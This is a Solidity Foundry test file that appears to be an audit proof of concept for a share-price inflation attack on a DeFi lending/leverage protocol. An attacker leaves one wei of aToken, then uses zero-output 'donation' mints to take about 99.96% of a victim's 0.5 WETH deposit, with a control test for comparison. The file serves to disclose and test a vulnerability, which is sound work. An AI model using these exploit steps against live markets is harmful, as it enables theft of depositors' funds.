// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import "./BaseA.sol";

/// Claim A-01: aToken share-price inflation in an empty/new market.
/// Real contracts: Covenant, LatentSwapLEX (+ LatentSwapLogic/Uint512 libraries), SynthToken, CovenantCurator, ChainlinkOracle.
/// Mocked: only the Chainlink aggregator feed (constant 3000 USD/WETH) and the two ERC20s (plain OZ ERC20).
/// Attacker (eve) uses only public mint/redeem/swap; the victim (alice) uses mint with default zero slippage limits.
contract InflationA is BaseA {
    function setUp() public { _deploy(30, 8000, 1.2e18, 365 days, 18, 6, 3000e8); }

    function _setupInflation() internal returns (uint256 eveStart) {
        eveStart = base.balanceOf(eve);
        // 1. first depositor mints, then redeems everything except 1 wei of aToken (all zTokens burnt)
        (uint256 a0, uint256 z0) = _mint(eve, 1e18);
        _redeem(eve, a0 - 1, z0);
        assertEq(aTok.totalSupply(), 1);
        assertEq(zTok.totalSupply(), 0);
        // 2. tiny base->zToken swap so that later mints return zTokens > 0 (passes checkMintOutputs)
        _swap(eve, AssetType.BASE, AssetType.DEBT, 1e12, true);
        // 3. "donation" mints: each adds less leverage-dex value than the market already holds,
        //    so _dexToSynth floors the aToken output to 0 and all new equity accrues to the single aToken wei
        for (uint256 i; i < 9; i++) {
            (uint256 a, ) = _mint(eve, (_baseSupply() * 9) / 10);
            assertEq(a, 0, "donation mint returns 0 aTokens");
        }
        assertEq(aTok.totalSupply(), 1);
        assertLe(_baseSupply(), uint256(1) << 60); // stays in the no-cap "small market" regime
    }

    function test_A01_aTokenInflation_victimDepositStolen() public {
        uint256 eveStart = _setupInflation();

        _tick(1 hours);
        // victim deposits 0.5 WETH (minATokenAmountOut = minZTokenAmountOut = 0)
        uint256 aliceStart = base.balanceOf(alice);
        (uint256 va, uint256 vz) = _mint(alice, 0.5e18);
        assertEq(va, 0, "victim receives 0 aTokens");
        assertGt(vz, 0);

        _tick(1 hours);
        uint256 vOut = _redeem(alice, 0, vz); // victim exits with all she received
        uint256 victimLoss = aliceStart - base.balanceOf(alice);
        emit log_named_uint("victim deposit", 0.5e18);
        emit log_named_uint("victim got back", vOut);
        emit log_named_uint("victim loss", victimLoss);

        // attacker exits: its zTokens, then its single aToken wei (full redeem of the market)
        _redeem(eve, 0, zTok.balanceOf(eve));
        _redeem(eve, 1, 0);
        int256 evePnl = int256(base.balanceOf(eve)) - int256(eveStart);
        emit log_named_int("attacker PnL", evePnl);

        assertGt(victimLoss, 0.49e18, "victim loses > 98% of a 0.5 WETH deposit");
        assertGt(evePnl, 0.49e18, "attacker gains the victim's deposit");
        // harm in numbers (step 05b): alice (victim) loses exactly this much WETH, eve (attacker) gains exactly the same
        assertEq(victimLoss, 499837081452725993, "alice loses 0.499837081452725993 WETH of her 0.5 WETH deposit");
        assertEq(evePnl, int256(victimLoss), "eve's net gain equals alice's loss, wei for wei");
        assertEq(0.5e18 - vOut, victimLoss, "alice got back only 162918547274007 wei of 0.5 WETH");
        assertEq(victimLoss * 10_000 / 0.5e18, 9996, "loss = 99.96% (9996 bps) of alice's deposit");
    }

    /// control: same victim deposit into a fresh market without the attacker setup loses only fees
    function test_A01_control_noAttack() public {
        (uint256 a0, uint256 z0) = _mint(bob, 1e18);
        _tick(1 hours);
        uint256 aliceStart = base.balanceOf(alice);
        (uint256 va, uint256 vz) = _mint(alice, 0.5e18);
        assertGt(va, 0);
        _tick(1 hours);
        _redeem(alice, va, vz);
        uint256 loss = aliceStart - base.balanceOf(alice);
        emit log_named_uint("control victim loss (fees)", loss);
        assertLt(loss, 0.01e18);
        a0; z0;
    }
}
